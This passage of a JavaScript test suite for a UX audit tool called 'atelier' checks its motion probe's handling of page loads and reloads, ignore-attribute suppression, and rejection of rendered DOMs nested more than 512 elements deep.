        await page.waitForFunction(() => performance.getEntriesByType('navigation')[0]?.type === 'reload' && document.readyState === 'complete');
        await page.goto('about:blank');
      }
    }, 60_000);

    it('does not start in a document that is still loading', async () => {
      await motionOf('<script>window.early = __atelierMotion.start();</script>');
      expect(await page.evaluate(() => window.early)).toBeNull();
    }, 60_000);

    it('drops the result when the page loads itself again on the way down', async () => {
      const body = `<p class="float">Text</p><div style="height: 5000px"></div><script>history.scrollRestoration = 'manual'; addEventListener('scroll', () => location.reload(), { once: true });</script>`;
      await expect(motionOf(body, FLOAT)).rejects.toThrow('the page navigated while the motion probe ran, so its result was dropped');
    }, 60_000);

    it('reaches the report through the whole audit, except where data-atelier-ignore says not to', async () => {
      const audit = (url) => auditRuntimeUx({
        url, dynamic: true, areas: ['transitions'], write: false, brand: null, timestamp: FIXED_TS,
        dynamicLimits: { settleMs: 100, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1, motionTimeoutMs: 60_000 },
      });
      const found = await audit(join(DYNAMIC_FIXTURES, 'motion', 'index.html'));
      expect(found.raw.errors).toEqual([]);
      expect(outcome(found, PERSISTS)).toEqual({ status: 'failed', suppressed: 1, nodes: ['#hero', '#offer'] });
      // It is worth knowing and does not fail the audit.
      expect(found.pass).toBe(true);

      for (const path of [join(REPO_ROOT, 'plugins', 'atelier', 'examples', 'page.html'), join(FIXTURES_DIR, 'e2e', 'clean', 'index.html')]) {
        const clean = await audit(path);
        expect(clean.raw.errors, path).toEqual([]);
        expect(outcome(clean, PERSISTS), path).toMatchObject({ status: 'passed', nodes: [] });
      }
    }, 120_000);
  });
});

describe('rendered DOM depth', () => {
  it('skips the rendered re-check with an error when script builds a DOM nested past the limit', async () => {
    const { dir, cleanup } = tempDir('ux-deep-');
    try {
      writeFiles(dir, { 'index.html': '<!doctype html><html lang="en"><head><title>t</title></head><body><main><img src="a.png"></main></body></html>' });
      const deep = `${'<div>'.repeat(600)}x${'</div>'.repeat(600)}`;
      const res = await auditRuntimeUx({
        url: join(dir, 'index.html'), dynamic: true, write: false, brand: null, timestamp: FIXED_TS,
        dynamicImpl: async () => ({ ...emptyFacts(), rendered: { html: `<!doctype html><html><body>${deep}</body></html>` } }),
      });
      expect(res.raw.errors.map((e) => e.message)).toContain('the rendered DOM nests more than 512 elements deep, so it was not re-checked');
      expect(res.raw.errors.find((e) => /nests more than 512/.test(e.message)).phase).toBe('dynamic');
    } finally {
      cleanup();
    }
  });
});
